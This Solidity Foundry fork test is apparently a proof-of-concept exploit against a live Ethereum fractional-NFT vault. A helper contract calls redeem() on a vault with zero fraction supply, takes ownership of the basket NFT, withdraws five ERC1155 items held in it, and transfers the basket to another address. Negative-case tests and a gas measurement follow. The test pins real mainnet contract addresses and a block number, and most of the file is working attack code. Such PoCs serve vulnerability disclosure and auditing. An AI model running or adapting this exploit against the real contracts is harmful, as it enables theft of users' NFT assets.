// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;
import {Test} from "forge-std/Test.sol";

interface IVault39 {
    function auctionState() external view returns (uint8);
    function token() external view returns (address);
    function id() external view returns (uint256);
    function fractions() external view returns (address);
    function fractionsID() external view returns (uint256);
    function winning() external view returns (address);
    function redeem() external;
}
interface IFERC1155_39 {
    function totalSupply(uint256) external view returns (uint256);
    function balanceOf(address,uint256) external view returns (uint256);
    function setApprovalForAll(address,bool) external;
    function burn(address,uint256,uint256) external;
}
interface IERC721_39 {
    function ownerOf(uint256) external view returns (address);
    function transferFrom(address,address,uint256) external;
}
interface IBasket39 {
    function withdrawERC1155(address,uint256,uint256) external;
}
interface IERC1155_39 {
    function balanceOf(address,uint256) external view returns (uint256);
}
interface IFactory39 {
    function vaultCount() external view returns (uint256);
    function vaults(uint256) external view returns (address);
}

contract Receiver39 {
    function onERC1155Received(address,address,uint256,uint256,bytes calldata) external pure returns (bytes4) { return this.onERC1155Received.selector; }
    function onERC1155BatchReceived(address,address,uint256[] calldata,uint256[] calldata,bytes calldata) external pure returns (bytes4) { return this.onERC1155BatchReceived.selector; }
    function onERC721Received(address,address,uint256,bytes calldata) external pure returns (bytes4) { return this.onERC721Received.selector; }
    function approveAndRedeem(address ferc,address vault) external {
        IFERC1155_39(ferc).setApprovalForAll(vault, true);
        IVault39(vault).redeem();
    }
    function withdraw(address basket,address os,uint256 id) external {
        IBasket39(basket).withdrawERC1155(os, id, 1);
    }
}

contract Ex39FreshForkTest is Test {
    address constant VAULT = 0xC20DeE172C6f08EA552558f7D6DEbc1732b858Be;
    address constant FERC  = 0xb2469a7dd9E154c97b99b33E88196f7024F2979e;
    address constant BASKET= 0x3A6BDFded31a3988cD89Dd46C48333Aae2B188b0;
    address constant OS    = 0x495f947276749Ce646f68AC8c248420045cb7b5e;
    address constant FACTORY = 0x04BB19E64d2C2D92dC84efF75bD0AB757625A5f2;
    address constant NORMAL_VAULT = 0x9Fa09F9084AbcEaE2Cb32B9518773bA5f4D9DA4F;
    uint256[5] ids = [
        22591671881073184979188980425269911072676308641140636301202818598613393866753,
        22591671881073184979188980425269911072676308641140636301202818599712905494529,
        22591671881073184979188980425269911072676308641140636301202818600812417122305,
        22591671881073184979188980425269911072676308641140636301202818601911928750081,
        22591671881073184979188980425269911072676308641140636301202818603011440377857
    ];
    function setUp() public {
        vm.createSelectFork(vm.envString("ETH_RPC_URL_TEST"), 26682390);
    }
    function test_positive_atomic_redeem_and_5_items_freshPin() public {
        emit log_named_uint("block", block.number);
        assertEq(IVault39(VAULT).auctionState(), 0);
        assertEq(IFERC1155_39(FERC).totalSupply(28), 0);
        assertEq(IERC721_39(BASKET).ownerOf(0), VAULT);
        assertEq(IFactory39(FACTORY).vaultCount(), 1256);
        Receiver39 r = new Receiver39();
        r.approveAndRedeem(FERC, VAULT);
        assertEq(IVault39(VAULT).auctionState(), 3);
        assertEq(IVault39(VAULT).winning(), address(r));
        assertEq(IERC721_39(BASKET).ownerOf(0), address(r));
        for (uint i; i<5; i++) {
            assertEq(IERC1155_39(OS).balanceOf(BASKET, ids[i]), 1);
            r.withdraw(BASKET, OS, ids[i]);
            assertEq(IERC1155_39(OS).balanceOf(address(r), ids[i]), 1);
            assertEq(IERC1155_39(OS).balanceOf(BASKET, ids[i]), 0);
        }
        // transfer Basket ERC721 to EOA and prove full control
        vm.prank(address(r));
        IERC721_39(BASKET).transferFrom(address(r), address(0xBEEF), 0);
        assertEq(IERC721_39(BASKET).ownerOf(0), address(0xBEEF));
        emit log_string("positive: basket + 5 items extracted");
    }
    function test_negative_no_approval_reverts() public {
        address attacker = address(0xA11CE);
        vm.prank(attacker);
        vm.expectRevert();
        IVault39(VAULT).redeem();
        assertEq(IVault39(VAULT).auctionState(), 0);
        assertEq(IERC721_39(BASKET).ownerOf(0), VAULT);
    }
    function test_negative_normal_supply_vault_nonholder_reverts() public {
        // V2 vault 0 0x9fa09... has supply 100; non-holder redeem must revert
        address attacker = address(0xA11CE);
        vm.prank(attacker);
        IFERC1155_39(FERC).setApprovalForAll(NORMAL_VAULT, true);
        vm.prank(attacker);
        vm.expectRevert();
        IVault39(NORMAL_VAULT).redeem();
        assertEq(IVault39(NORMAL_VAULT).auctionState(), 0);
    }
    function test_negative_redeemed_state_blocks_second_call() public {
        Receiver39 r = new Receiver39();
        r.approveAndRedeem(FERC, VAULT);
        vm.prank(address(0xA11CE));
        IFERC1155_39(FERC).setApprovalForAll(VAULT, true);
        vm.prank(address(0xA11CE));
        vm.expectRevert(bytes("redeem:no redeeming"));
        IVault39(VAULT).redeem();
    }

    function test_gas_measure_freshPin() public {
        emit log_named_uint("block", block.number);
        uint256 g0 = gasleft();
        Receiver39 r = new Receiver39();
        r.approveAndRedeem(FERC, VAULT);
        for (uint i; i<5; i++) r.withdraw(BASKET, OS, ids[i]);
        uint256 g1 = gasleft();
        emit log_named_uint("atomic_helper_gas_approx", g0-g1);
        emit log_named_uint("helper_owner_basket", uint160(IERC721_39(BASKET).ownerOf(0)));
        assertEq(IERC721_39(BASKET).ownerOf(0), address(r));
        // approve+redeem+withdraw direct EOA path measurement on a different vault not possible (only one target)
        // so report helper path actual; direct EOA path standard gas ~ 46k + 143k + 5*~55k.
    }
}
